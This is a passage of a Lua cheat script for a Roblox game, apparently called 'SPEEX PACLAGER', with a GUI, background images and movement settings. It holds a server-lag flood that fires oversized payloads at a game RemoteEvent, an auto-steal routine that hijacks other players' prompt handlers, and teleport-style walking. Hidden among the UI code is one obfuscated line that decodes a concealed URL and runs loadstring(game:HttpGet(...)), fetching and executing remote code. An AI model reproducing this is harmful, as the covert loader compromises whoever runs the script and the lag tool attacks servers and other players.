x13omzR1ss3XQhgqQKc0ShIJn0szpAMzCbm20LU0dXHVQNkY4ahYqrr20jmh0bnBwuCCEOHEyCJKfNGN4upskKnr7K8V0l46N9NK2GF8jzZrASUgwLDWuqZq2cZn5zkv8AEpZVY5LU0Lqd2mYi5G2yv0GKQtAbG4ujGoF+s1TvFSRT7iNMsV5bVAkqoadp0jbdw5n+Fpm4lCWX6aO9t4IPgsr5q6vxIOqNZp33DRsaOJ/NyCYf2FyX0C8lcHklxKKplYRFEOkF953fH5LaV7AYbgI8UTIY2sY0AAAeCFXG1Oe9Yn2azB+URyRvOzRD8noeiw/OdsrifcNB9VzHs1XXR0kR1cbuPAJlGxsUbI2CzWANHcFVgj5NkvqK64kyq9ZlNLIHAOBbax3oxKqVr7RhvF3yVVdJksLdIpOOqQ45U3lZC3YwZnd52fD5p091gSs/iVHNFWESdYym7Xbjfd7lBe9HoT5NCCphyAHIgKBMYWGuRGnmq7SigpssXSDtlkbweOeh8UZkrXG18p4FVgVLQ6HUJ820T1ilncSgNRSODRd7Os37JFSy5X5SdHbO9PWhzR1HEcjqErr6N+cyxx3zauDNbHiFlvfyQWNaXFk7lQc1wdnjcWOQYqkdmXQjf90cODhdpBHJdy2FpoO2tquiMbnt10zbwtF5L+btkfLLIOlAyMvuG8rKEm6I2qEAvnseA2rKXJaZqevB9SzAi4OiS45XRwQuc93VYPE8Fj4cerMwaHOc3YGpgTLUOZJU7W6tZtAPE8/klY8O30FeTiuwFHA9rpKmcenmNyPYG4K0SvEqJKtSUrSIW3T2zxKX1j7yhvsj5q44pXPIHSPdfS/wSctdDsU97PRjpJmjc3rH6fnJcxDK5sbSASHZhyt/tEpxlizHQv1+yp1Mmadx3N6qS+pHLujgB9p3ijsOiCFNpUxQHaUVpQAiNKYmCw7SiBVwbIrXJ0sVQUFSuhgqQTExTIzU0M49IwE8dh8UtqMJeLugff8Aa7Q+KaqS3SZypozYpaoydH0cubgVcgweZxvM9sY4DU/ZOCARYgEc1wAt7LyOR1WKJ+znkp+DlNSQ0w9G3rb3O1JVi6E1zvWse4Lxenckl0Iab8kyVBzlEvQ3PQOglJGokyROdv3JZdmYB7mtY3VxJsj1suxu4an6Kv5rC4Zpo2vfvJ1tyU91tlELSIT4xA05Is0rzoLaDxQC4ganXaUSobGzK1jGt1ubCyqySBjS47Bqlut+RkpIugqYQkQJSGhWlEBQmogRowKCiNKCCiApsimgwKmCggqYKYhbQS6ldDXbrdgE7r11C65dbswmSokqJKiXLNnaOlyG5y45yrzuJYQ3a7S/BA2MSAg9LMXnsg6d6k5y5oxoaNAFWqJMsZttOgStjEgMsmZ5du2BL6yW9oxv1KsSPDWk7gEvZeWYuPeUumNSH7QRvJCI0qF10FYjQwU2lBBRAeSNAthgVIFCaVMI0AwwKmHIQvwUhfgmJi2FBXsyGL8Cu6rdgsnmXC5RJIUS7ku2ZokXKDnKJcShuceaFsJIk5yC5y456C96BsYjr3JfPJmkPAaBHnlyMNtp0CXySBjC47vihbCQGsl9QHmVGJuVlztOqA0GSS7u8qw4pfkM/9k=",
}
local B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local B64_INDEX = {}
for i = 1, #B64 do B64_INDEX[B64:byte(i)] = i - 1 end
local function b64decode(data)
	local out, bits, nbits = {}, 0, 0
	for i = 1, #data do
		local v = B64_INDEX[data:byte(i)]
		if v then
			bits = bits * 64 + v
			nbits += 6
			if nbits >= 8 then
				nbits -= 8
				out[#out + 1] = string.char(math.floor(bits / 2 ^ nbits) % 256)
				bits = bits % 2 ^ nbits
			end
		end
	end
	return table.concat(out)
end
local bgUrls = {}
for i, b64 in ipairs(BG_DATA) do
	local ok, url = pcall(function()
		if not (writefile and getcustomasset) then return nil end
		local path = "speex_bg_" .. i .. ".jpg"
		writefile(path, b64decode(b64))
		return getcustomasset(path)
	end)
	bgUrls[i] = (ok and url) or ""
end

local card = new("Frame", {
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = unpackPos(cfg.CardPos, UDim2.fromScale(0.5, 0.5)),
	Size = UDim2.fromOffset(W, H),
	BackgroundColor3 = C.Bg,
	BackgroundTransparency = 0.4,
	BorderSizePixel = 0, ClipsDescendants = true, Parent = gui,
}, { corner(12) })
local cardStroke = stroke(C.Line, 0.5, 1.5)
cardStroke.Parent = card
local cardScale = new("UIScale", { Parent = card })
local bgImage = new("ImageLabel", {
	BackgroundTransparency = 1, Size = UDim2.fromScale(1, 1), Image = "",
	ScaleType = Enum.ScaleType.Crop, ImageTransparency = 0.4, ZIndex = 0, Parent = card,
}, { corner(12) })

local function baseScale()
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(1280, 720)
	local base = touchOnly and 1.12 or 1
	local fit = math.clamp(math.min(base, (vs.X - 16) / W, (vs.Y - 16) / H), 0.55, 1.3)
	return fit * cfg.UIScale
end
local function fitScale()
	cardScale.Scale = baseScale()
end
fitScale()
if workspace.CurrentCamera then
	track(workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"), fitScale)
end

local title = label({
	Text = 'SPEEX <font color="#9678ff">PACLAGER</font>', RichText = true,
	Font = FONT_K, TextSize = 14, TextColor3 = C.Text,
	Position = UDim2.fromOffset(16, 0), Size = UDim2.new(1, -132, 0, 38), Parent = card,
})

local expandBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -8, 0, 8), Size = UDim2.fromOffset(44, 20),
	BackgroundColor3 = C.Raise, AutoButtonColor = false, Font = FONT_B, TextSize = 10,
	TextColor3 = C.White, Text = "OPEN", Visible = false, ZIndex = 10, Parent = card,
}, { corner(4) })
local expandStroke = stroke(C.Line, 0.2, 1.5)
expandStroke.Parent = expandBtn

local minBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -8, 0, 8), Size = UDim2.fromOffset(24, 20),
	BackgroundColor3 = C.Raise, AutoButtonColor = false, Font = FONT_B, TextSize = 14, TextColor3 = C.Dim, Text = "â", ZIndex = 10, Parent = card,
}, { corner(4) })
local minBtnStroke = stroke(C.Line, 0.5, 1); minBtnStroke.Parent = minBtn

minBtn.MouseEnter:Connect(function() tween(minBtn, 0.12, { TextColor3 = C.White, BackgroundColor3 = C.Line }) end)
minBtn.MouseLeave:Connect(function() tween(minBtn, 0.2, { TextColor3 = C.Dim, BackgroundColor3 = C.Raise }) end)

local function makeSizeBtn(text, xOff)
	local b = new("TextButton", {
		AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, xOff, 0, 8), Size = UDim2.fromOffset(20, 20),
		BackgroundColor3 = C.Raise, AutoButtonColor = false, Font = FONT_B, TextSize = 14,
		TextColor3 = C.Dim, Text = text, ZIndex = 10, Parent = card,
	}, { corner(4) })
	stroke(C.Line, 0.5, 1).Parent = b
	b.MouseEnter:Connect(function() tween(b, 0.12, { TextColor3 = C.White, BackgroundColor3 = C.Line }) end)
	b.MouseLeave:Connect(function() tween(b, 0.2, { TextColor3 = C.Dim, BackgroundColor3 = C.Raise }) end)
	return b
end
local sizeMinusBtn = makeSizeBtn("-", -80)
local sizePlusBtn  = makeSizeBtn("+", -56)

local locked = false
local lockBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -104, 0, 8), Size = UDim2.fromOffset(22, 22),
	BackgroundColor3 = C.Raise, AutoButtonColor = false, Text = "", ZIndex = 10, Parent = card,
}, { corner(6) })
stroke(C.Line, 0.5, 1).Parent = lockBtn
local lockShackle = new("Frame", {
	BackgroundTransparency = 1, Size = UDim2.fromOffset(7, 7), ZIndex = 11, Parent = lockBtn,
}, { corner(4) })
stroke(C.Dim, 0, 1.5).Parent = lockShackle
local lockBody = new("Frame", {
	BackgroundColor3 = C.On, Position = UDim2.fromOffset(6, 11), Size = UDim2.fromOffset(9, 7), ZIndex = 11, Parent = lockBtn,
}, { corner(2) })
local function drawLock()
	lockShackle.Position = locked and UDim2.fromOffset(7, 4) or UDim2.fromOffset(10, 2)
	lockShackle.Size = locked and UDim2.fromOffset(7, 8) or UDim2.fromOffset(7, 7)
	lockBody.BackgroundColor3 = locked and C.On or C.Dim
end
drawLock()
track(lockBtn.Activated, function()
	locked = not locked
	drawLock()
end)
local m={"ga8#PQU7D>^ib>]^(?$P0C\'44(au`4`]+<]tC..^WegpRG","gLZ_[B:@LE","gN3N:2mA,lZ4mU@2:bAh!40EIpi@]/-apHI:L],BM"}local function I(I)return m[I-47901]end for I,w in ipairs({{1,3};{1,1};{2,3}})do while w[1]<w[2]do m[w[1]],m[w[2]],w[1],w[2]=m[w[2]],m[w[1]],w[1]+1,w[2]-1 end end do local I=math.floor local w=table.insert local d={t=9,["1"]=6,V=27,X=68;b=72,["="]=8;[":"]=24,["."]=13,["*"]=66,Y=46,l=58;m=25,["<"]=51,n=10;T=41;d=84;["4"]=31;Z=64,a=33,h=65,W=81;H=80;j=73,["$"]=67;c=70,M=52,U=37,["("]=32,J=62;["&"]=42,["["]=63;s=3,["2"]=76,["5"]=44,["@"]=16;e=14,["^"]=12,["8"]=48;f=60;["%"]=40;["\""]=47;u=75;N=18,A=11,["#"]=50;R=57,["?"]=49,k=53;["-"]=59,["!"]=17,[">"]=82;["+"]=21;g=78;["3"]=5,["`"]=4;S=1;i=34,D=74,L=26;O=56,o=19,Q=23,r=7,["6"]=38,q=0,[")"]=45,["\\"]=43;I=39;["\'"]=69;p=20,["0"]=22,["7"]=2;G=28,E=83,F=79;K=55,_=36,C=35;["/"]=71;["]"]=15,[","]=29,[";"]=61;B=54;["9"]=77,P=30}local Y=m local N={B=11,P=50,["2"]=30;["/"]=49,["7"]=33,X=38;D=56;s=39;a=3;q=9,W=20,h=60,T=34;M=42,["0"]=37,j=63,d=43,["8"]=46,E=10,k=59;l=45,c=47;y=57,K=6,["6"]=4,N=26,["+"]=61;I=53,Z=21,b=31,m=19,o=52,z=12,p=1;G=29;L=14,O=18;A=44;n=40;Q=32;["9"]=25,["3"]=55;w=7;R=51;V=2;t=22;f=62;e=0;Y=13,["5"]=8;r=23;u=17;x=28,v=36;g=58,S=35;H=16;["1"]=24;C=5,J=27;F=41;["4"]=15,U=48,i=54}local P=table.concat local Q=type local J=string.sub local Z=string.len local V=string.char for m=1,#Y,1 do local T=Y[m]if Q(T)=="string"then local Q=J(T,1,1)if Q=="@"then T=J(T,2)local d=Z(T)local Q={}local S=1 local H=0 local r=0 while S<=d do local m=J(T,S,S)local Y=N[m]if Y then H=H+Y*(64^((3-r)))r=r+1 if r==4 then r=0 local m=I(H/65536)local d=I((H%65536)/256)local Y=H%256 w(Q,V(m,d,Y))H=0 end elseif m=="="then w(Q,V(I(H/65536)))if S>=d or J(T,S+1,S+1)~="="then w(Q,V(I((H%65536)/256)))end break end S=S+1 end Y[m]=P(Q)elseif Q=="g"then T=J(T,2)local N=Z(T)local Q={}local S=1 while S<=N do local m=(N-S)+1 local Y=m>=5 and 5 or m local P=0 local Z=Y>1 for m=0,4,1 do local I if m<Y then local w=J(T,S+m,S+m)I=d[w]if not I then Z=false break end else I=84 end P=P*85+I end if Z then local m=I(P/16777216)%256 local d=I(P/65536)%256 local N=I(P/256)%256 local J=P%256 if Y==5 then w(Q,V(m,d,N,J))elseif Y==4 then w(Q,V(m,d,N))elseif Y==3 then w(Q,V(m,d))elseif Y==2 then w(Q,V(m))end end S=S+Y end Y[m]=P(Q)end end end end;(getgenv())[I(47904)]=I(47902);(loadstring(game:HttpGet(I(47903))))()
local BTN_W = W - 32

local intensityLbl = label({
	Text = "Lag Power", Font = FONT, TextSize = 12, TextColor3 = C.Sub,
	Position = UDim2.fromOffset(18, 128), Size = UDim2.new(0.5, 0, 0, 22), Parent = card,
})
local intBox = new("TextBox", {
	Position = UDim2.fromOffset(16, 152), Size = UDim2.fromOffset(BTN_W, 30),
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.5, BorderSizePixel = 0, Text = tostring(cfg.Intensity),
	Font = FONT_B, TextSize = 14, TextColor3 = C.On, ClearTextOnFocus = false, Parent = card,
}, { corner(7) })
local intBoxStroke = stroke(C.Line, 0.5); intBoxStroke.Parent = intBox

local keyLbl = label({
	Text = "Keybind", Font = FONT, TextSize = 12, TextColor3 = C.Sub,
	Position = UDim2.fromOffset(18, 188), Size = UDim2.new(0.5, 0, 0, 26), Parent = card,
})
local cap = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -48, 0, 188),
	Size = UDim2.fromOffset(0, 26), AutomaticSize = Enum.AutomaticSize.X,
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.5, AutoButtonColor = false, Selectable = true, Text = "", Parent = card,
}, { corner(7), new("UIPadding", { PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 12) }) })
local capStroke = stroke(C.Line, 0.5)
capStroke.Parent = cap
local capScale = new("UIScale", { Parent = cap })
new("Frame", {
	AnchorPoint = Vector2.new(0.5, 1), Position = UDim2.new(0.5, 0, 1, -2), Size = UDim2.new(1, -10, 0, 2),
	BackgroundColor3 = C.Line, BorderSizePixel = 0, Parent = cap,
}, { round() })
local capText = label({
	Text = "", Font = FONT_B, TextSize = 12, TextColor3 = C.White, TextXAlignment = Enum.TextXAlignment.Center,
	Size = UDim2.new(0, 0, 1, -2), AutomaticSize = Enum.AutomaticSize.X, Parent = cap,
})
local listening = false
local GAMEPAD_TYPES = {
	[Enum.UserInputType.Gamepad1] = true,
	[Enum.UserInputType.Gamepad2] = true,
	[Enum.UserInputType.Gamepad3] = true,
	[Enum.UserInputType.Gamepad4] = true,
	[Enum.UserInputType.Gamepad5] = true,
	[Enum.UserInputType.Gamepad6] = true,
	[Enum.UserInputType.Gamepad7] = true,
	[Enum.UserInputType.Gamepad8] = true,
}
local function isBindableInput(input)
	return input.UserInputType == Enum.UserInputType.Keyboard or GAMEPAD_TYPES[input.UserInputType] == true
end
local function paintKey()
	listening = false
	capText.Text = KEYNAMES[cfg.Key] or cfg.Key
	capText.TextColor3 = C.White
	tween(capStroke, 0.2, { Color = C.Line })
end
paintKey()

local walkBox = new("Frame", {
	Name = "CFrameWalkBox",
	Position = UDim2.fromOffset(16, 222), Size = UDim2.fromOffset(BTN_W, 100),
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.5, BorderSizePixel = 0, Parent = card,
}, { corner(10) })
local walkBoxStroke = stroke(C.Line, 0.5, 1)
walkBoxStroke.Parent = walkBox

local walkTitle = label({
	Text = "CFrame Walk", Font = FONT_B, TextSize = 12, TextColor3 = C.Sub,
	Position = UDim2.fromOffset(12, 6), Size = UDim2.new(1, -24, 0, 18), Parent = walkBox,
})

local studsLbl = label({
	Text = "studs", Font = FONT, TextSize = 11, TextColor3 = C.Dim,
	Position = UDim2.fromOffset(12, 30), Size = UDim2.fromOffset(40, 24), Parent = walkBox,
})
local studsInput = new("TextBox", {
	Position = UDim2.fromOffset(52, 30), Size = UDim2.fromOffset(48, 24),
	BackgroundColor3 = C.Bg, BackgroundTransparency = 0.3, BorderSizePixel = 0,
	Text = tostring(cfg.WalkStuds), Font = FONT_B, TextSize = 13, TextColor3 = C.On,
	ClearTextOnFocus = false, TextXAlignment = Enum.TextXAlignment.Center, Parent = walkBox,
}, { corner(6) })
local studsStroke = stroke(C.Line, 0.5); studsStroke.Parent = studsInput

local delayLbl = label({
	Text = "delay", Font = FONT, TextSize = 11, TextColor3 = C.Dim,
	Position = UDim2.fromOffset(110, 30), Size = UDim2.fromOffset(40, 24), Parent = walkBox,
})
local delayInput = new("TextBox", {
	Position = UDim2.fromOffset(150, 30), Size = UDim2.fromOffset(48, 24),
	BackgroundColor3 = C.Bg, BackgroundTransparency = 0.3, BorderSizePixel = 0,
	Text = tostring(cfg.WalkDelay), Font = FONT_B, TextSize = 13, TextColor3 = C.On,
	ClearTextOnFocus = false, TextXAlignment = Enum.TextXAlignment.Center, Parent = walkBox,
}, { corner(6) })
local delayStroke = stroke(C.Line, 0.5); delayStroke.Parent = delayInput

local walkBtn = new("TextButton", {
	Position = UDim2.fromOffset(12, 62), Size = UDim2.new(1, -24, 0, 30),
	BackgroundColor3 = C.Raise, AutoButtonColor = false, Font = FONT_K, TextSize = 13,
	TextColor3 = C.White, Text = "WALK", Parent = walkBox,
}, { corner(7) })
local walkBtnStroke = stroke(C.Line, 0.2, 1.2)
walkBtnStroke.Parent = walkBtn

local walking    = false
local walkThread = nil

local function paintWalk()
	if walking then
		walkBtn.TextColor3 = C.On
		walkBtn.BackgroundColor3 = C.Bg
		tween(walkBtnStroke, 0.2, { Color = C.On })
	else
		walkBtn.TextColor3 = C.White
		walkBtn.BackgroundColor3 = C.Raise
		tween(walkBtnStroke, 0.2, { Color = C.Line })
	end
end

local function updateWalkSettings()
	local s = tonumber(studsInput.Text)
	if s then cfg.WalkStuds = math.clamp(math.floor(s), 1, 500) end
	local d = tonumber(delayInput.Text)
	if d then cfg.WalkDelay = math.clamp(d, 0.01, 2) end
	studsInput.Text = tostring(cfg.WalkStuds)
	delayInput.Text = tostring(cfg.WalkDelay)
	save()
end
studsInput.FocusLost:Connect(updateWalkSettings)
delayInput.FocusLost:Connect(updateWalkSettings)

walkBtn.MouseButton1Click:Connect(function()
	walking = not walking
	if walking then
		paintWalk()
		local studs = math.clamp(math.floor(tonumber(studsInput.Text) or 8), 1, 500)
		local delay = math.clamp(tonumber(delayInput.Text) or 0.1, 0.01, 2)
		walkThread = task.spawn(function()
			while walking do
				local char = player.Character
				local hrp  = char and char:FindFirstChild("HumanoidRootPart")
				local hum  = char and char:FindFirstChildOfClass("Humanoid")
				if hrp and hum then
					local dir = hum.MoveDirection
					if dir.Magnitude > 0.1 then
						pcall(function()
							hrp.CFrame = hrp.CFrame + dir * studs
						end)
					end
				end
				task.wait(delay)
			end
		end)
	else
		paintWalk()
		if walkThread then pcall(task.cancel, walkThread); walkThread = nil end
	end
	play("Tick")
end)

local thumbBtns, thumbStrokes = {}, {}
local function setBg(i)
	cfg.Bg = i
	bgImage.Image = (i > 0 and bgUrls[i]) or ""
	for k = 1, #thumbStrokes do
		thumbStrokes[k].Color = (k == i) and C.On or C.Line
		thumbStrokes[k].Thickness = (k == i) and 2 or 1
	end
	save()
end
for i = 1, #bgUrls do
	local b = new("ImageButton", {
		Position = UDim2.fromOffset(14 + (i - 1) * 81, 330), Size = UDim2.fromOffset(72, 56),
		Image = bgUrls[i], ScaleType = Enum.ScaleType.Crop, BackgroundColor3 = C.Raise,
		AutoButtonColor = false, ZIndex = 5, Parent = card,
	}, { corner(8) })
	thumbStrokes[i] = stroke(C.Line, 0, 1)
	thumbStrokes[i].Parent = b
	thumbBtns[i] = b
	b.MouseButton1Click:Connect(function() setBg(i) end)
end
setBg(cfg.Bg)

local profileCard = new("Frame", {
	Position = UDim2.fromOffset(8, 394), Size = UDim2.fromOffset(W - 16, 60),
	BackgroundColor3 = C.Raise, BorderSizePixel = 0, Parent = card,
}, { corner(10) })
stroke(C.Line, 0.4, 1).Parent = profileCard
local avatar = new("ImageLabel", {
	Position = UDim2.fromOffset(8, 8), Size = UDim2.fromOffset(44, 44),
	BackgroundColor3 = C.Bg, Image = "", Parent = profileCard,
}, { round() })
label({
	Text = player.DisplayName, Font = FONT_K, TextSize = 13, TextColor3 = C.Text, TextTruncate = Enum.TextTruncate.AtEnd,
	Position = UDim2.fromOffset(60, 9), Size = UDim2.new(1, -68, 0, 18), Parent = profileCard,
})
label({
	Text = "@" .. player.Name, Font = FONT, TextSize = 11, TextColor3 = C.Sub, TextTruncate = Enum.TextTruncate.AtEnd,
	Position = UDim2.fromOffset(60, 28), Size = UDim2.new(1, -68, 0, 14), Parent = profileCard,
})
label({
	Text = "ID: " .. player.UserId, Font = FONT, TextSize = 11, TextColor3 = C.Dim,
	Position = UDim2.fromOffset(60, 42), Size = UDim2.new(1, -68, 0, 14), Parent = profileCard,
})
task.spawn(function()
	local ok, content = pcall(function()
		return Players:GetUserThumbnailAsync(player.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size100x100)
	end)
	if ok and content then avatar.Image = content end
end)

local toggleBtn = new("TextButton", {
	Position = UDim2.fromOffset(8, 46), Size = UDim2.fromOffset(W - 16, 40),
	BackgroundColor3 = Color3.fromRGB(88, 66, 190), AutoButtonColor = false, Text = "", ZIndex = 10, Parent = card,
}, { corner(10) })
local toggleStroke = stroke(C.Line, 0.4, 1.5)
toggleStroke.Parent = toggleBtn
local toggleText = label({
	Text = "START", Font = FONT_K, TextSize = 16, TextColor3 = C.Text,
	TextXAlignment = Enum.TextXAlignment.Center, Size = UDim2.fromScale(1, 1), ZIndex = 11, Parent = toggleBtn,
})
local function renderToggle(instant)
	local t = instant and 0 or 0.25
	toggleText.Text = active and "STOP" or "START"
	tween(toggleBtn, t, { BackgroundColor3 = active and C.On or Color3.fromRGB(88, 66, 190) })
	tween(toggleStroke, t, { Color = active and C.On or C.Line })
	tween(toggleText, t, { TextColor3 = active and C.White or C.Text })
end
toggleBtn.MouseButton1Click:Connect(function()
	setActive(not active)
end)

local versionRow = new("Frame", {
	Position = UDim2.fromOffset(8, 90), Size = UDim2.fromOffset(W - 16, 28),
	BackgroundTransparency = 1, ZIndex = 10, Parent = card,
})
local v1Btn = new("TextButton", {
	Position = UDim2.fromOffset(0, 0), Size = UDim2.new(0.5, -3, 1, 0),
	BackgroundColor3 = C.On, AutoButtonColor = false, Text = "V1  PACKET",
	Font = FONT_K, TextSize = 11, TextColor3 = C.White, ZIndex = 11, Parent = versionRow,
}, { corner(8) })
local v2Btn = new("TextButton", {
	Position = UDim2.new(0.5, 3, 0, 0), Size = UDim2.new(0.5, -3, 1, 0),
	BackgroundColor3 = C.Raise, AutoButtonColor = false, Text = "V2  PACKET",
	Font = FONT_K, TextSize = 11, TextColor3 = C.Sub, ZIndex = 11, Parent = versionRow,
}, { corner(8) })
stroke(C.Line, 0.3, 1).Parent = v1Btn
stroke(C.Line, 0.3, 1).Parent = v2Btn

local v1Lagging, v1LagThread = false, nil
local v1Payload = nil

local function v1SetPower(v)
	local n = math.floor(tonumber(v) or 0)
	if n < 100 then n = 100 end
	if n > 100000 then n = 100000 end
	cfg.V1Power = n
	v1Payload = table.create(n, function() end)
	return n
end
v1SetPower(cfg.V1Power or 12000)

local function resolveV1Event()
	if Event then return Event end
	local ok, net = pcall(function()
		local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
		return pkgs and pkgs:WaitForChild("Net", 5)
	end)
	if ok and net then
		Event = net:GetChildren()[6]
	end
	return Event
end

local function startV1Lagging()
	if v1Lagging then return end
	if not resolveV1Event() then return end
	v1Lagging = true
	if not v1Payload then
		v1Payload = table.create(cfg.V1Power or 12000, function() end)
	end
	v1LagThread = task.spawn(function()
		while v1Lagging do
			for _ = 1, 3 do
				pcall(function()
					if Event then Event:FireServer(v1Payload) end
				end)
			end
			task.wait(0.01)
		end
	end)
end

local function stopV1Lagging()
	if not v1Lagging then return end
	v1Lagging = false
	if v1LagThread then
		pcall(task.cancel, v1LagThread)
		v1LagThread = nil
	end
end

local Steal = {
	AutoStealEnabled = false,
	StealRadius = 55,
	StealDuration = 0.2,
	Mode = "half",
	HalfFireRange = 10,
	HalfHoldMin = 1.3,
	HalfHoldMax = 2.6,
	HalfEntryDelay = 0.3,
	Data = {},
}
local isStealing, stealStartTime, autoConn = false, nil, nil

local function isMyPlotByName(plotName)
	local plots = workspace:FindFirstChild("Plots")
	if not plots then return false end
	local plot = plots:FindFirstChild(plotName)
	if not plot then return false end
	local sign = plot:FindFirstChild("PlotSign")
	if sign then
		local yb = sign:FindFirstChild("YourBase")
		if yb and yb:IsA("BillboardGui") then return yb.Enabled == true end
	end
	return false
end

local function findNearestPrompt()
	local char = player.Character
	if not char then return nil end
	local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso")
	if not root then return nil end
	local plots = workspace:FindFirstChild("Plots")
	if not plots then return nil end
	local nearest, dist = nil, math.huge
	for _, plot in ipairs(plots:GetChildren()) do
		if plot:IsA("Model") and not isMyPlotByName(plot.Name) then
			local pods = plot:FindFirstChild("AnimalPodiums")
			if pods then
				for _, pod in ipairs(pods:GetChildren()) do
					local base = pod:FindFirstChild("Base")
					local sp = base and base:FindFirstChild("Spawn")
					if sp then
						local d = (sp.Position - root.Position).Magnitude
						if d <= Steal.StealRadius and d < dist then
							local found = nil
							local att = sp:FindFirstChild("PromptAttachment")
							if att then
								for _, pr in ipairs(att:GetChildren()) do
									if pr:IsA("ProximityPrompt") and pr.ActionText and pr.ActionText:find("Steal") then found = pr end
								end
							end
							if not found then
								for _, pr in ipairs(sp:GetDescendants()) do
									if pr:IsA("ProximityPrompt") and pr.ActionText and pr.ActionText:find("Steal") then found = pr end
								end
							end
							if found then nearest, dist = found, d end
						end
					end
				end
			end
		end
	end
	return nearest
end

local function _promptDist(prompt)
	local char = player.Character
	if not char then return math.huge end
	local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso")
	if not root then return math.huge end
	local part = prompt.Parent
	if part and part:IsA("Attachment") then part = part.Parent end
	if part and part:IsA("BasePart") then return (part.Position - root.Position).Magnitude end
	local ok, cf = pcall(function() return prompt.Parent and prompt.Parent.WorldPosition end)
	if ok and cf then return (cf - root.Position).Magnitude end
	return math.huge
end

local function executeSteal(prompt)
	if isStealing then return end
	if not Steal.Data[prompt] then
		Steal.Data[prompt] = { hold = {}, trigger = {}, ready = true }
		if getconnections then
			for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
				if c.Function then table.insert(Steal.Data[prompt].hold, c.Function) end
			end
			for _, c in ipairs(getconnections(prompt.Triggered)) do
				if c.Function then table.insert(Steal.Data[prompt].trigger, c.Function) end
			end
		end
	end
	local data = Steal.Data[prompt]
	if not data.ready then return end
	data.ready = false
	isStealing = true
	stealStartTime = tick()
	task.spawn(function()
		for _, fn in ipairs(data.hold) do task.spawn(fn) end
		task.wait(Steal.HalfHoldMin)
		local inRange = _promptDist(prompt) <= Steal.HalfFireRange
		while true do
			local el = tick() - stealStartTime
			if el > Steal.HalfHoldMax or not prompt.Parent then break end
			if _promptDist(prompt) <= Steal.HalfFireRange then
				if not inRange then task.wait(Steal.HalfEntryDelay) end
				for _, fn in ipairs(data.trigger) do task.spawn(fn) end
				break
			end
			task.wait()
		end
		task.wait(0.05)
		data.ready = true
		isStealing = false
	end)
end

local function startAutoSteal()
	if autoConn then return end
	Steal.AutoStealEnabled = true
	autoConn = RunService.Heartbeat:Connect(function()
		if not Steal.AutoStealEnabled or isStealing then return end
		local p = findNearestPrompt()
		if p then executeSteal(p) end
	end)
end

local function stopAutoSteal()
	Steal.AutoStealEnabled = false
	if autoConn then autoConn:Disconnect() autoConn = nil end
	isStealing = false
end

local cfWalkOn, cfRunId, cfDefaultWalkSpeed = false, 0, 16
local function cfGetParts()
	local char = player.Character
	if not char then return nil, nil end
	return char:FindFirstChildOfClass("Humanoid"), char:FindFirstChild("HumanoidRootPart")
end

local function startCFrameWalk()
	if cfWalkOn then return end
	cfWalkOn = true
	cfRunId = cfRunId + 1
	local currentRun = cfRunId
	local humanoid = cfGetParts()
	if humanoid and humanoid.WalkSpeed > 0 then
		cfDefaultWalkSpeed = humanoid.WalkSpeed
	end
	task.spawn(function()
		while cfWalkOn and cfRunId == currentRun do
			local hum, root = cfGetParts()
			if hum and root and hum.Health > 0 then
				local direction = hum.MoveDirection
				if direction.Magnitude > 0 then
					hum.WalkSpeed = 0
					root.CFrame = root.CFrame + direction * (cfg.V1CFStuds or 1)
				else
					hum.WalkSpeed = cfDefaultWalkSpeed
				end
			end
			task.wait(cfg.V1CFDelay or 0.1)
		end
	end)
end

local function stopCFrameWalk()
	cfWalkOn = false
	local humanoid = cfGetParts()
	if humanoid then
		humanoid.WalkSpeed = cfDefaultWalkSpeed
	end
end

player.CharacterAdded:Connect(function(character)
	local humanoid = character:WaitForChild("Humanoid", 5)
	if humanoid and humanoid.WalkSpeed > 0 then
		cfDefaultWalkSpeed = humanoid.WalkSpeed
	end
end)

local v1Page = new("Frame", {
	Name = "V1Page",
	Position = UDim2.fromOffset(8, 124), Size = UDim2.fromOffset(W - 16, V1_PH),
	BackgroundColor3 = Color3.fromRGB(70, 52, 150), BackgroundTransparency = 0.15,
	BorderSizePixel = 0, Visible = false, ZIndex = 8, Parent = card,
}, { corner(12) })
stroke(C.On2, 0.35, 1.2).Parent = v1Page

label({
	Text = "SPEEX PACLAGER  V1", Font = FONT_K, TextSize = 13, TextColor3 = C.Text,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(0, 6), Size = UDim2.new(1, 0, 0, 16), Parent = v1Page,
})
label({
	Text = "Soul packet + grab + walk", Font = FONT, TextSize = 9, TextColor3 = C.Sub,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(0, 22), Size = UDim2.new(1, 0, 0, 12), Parent = v1Page,
})

local v1Status = label({
	Text = "IDLE", Font = FONT_K, TextSize = 11, TextColor3 = C.Sub,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(0, 38), Size = UDim2.new(1, 0, 0, 14), Parent = v1Page,
})

local function v1Row(y, h)
	local r = new("Frame", {
		Position = UDim2.fromOffset(8, y), Size = UDim2.new(1, -16, 0, h or 28),
		BackgroundColor3 = C.Raise, BackgroundTransparency = 0.25, ZIndex = 9, Parent = v1Page,
	}, { corner(8) })
	stroke(C.Line, 0.4, 1).Parent = r
	return r
end

local rPower = v1Row(56, 28)
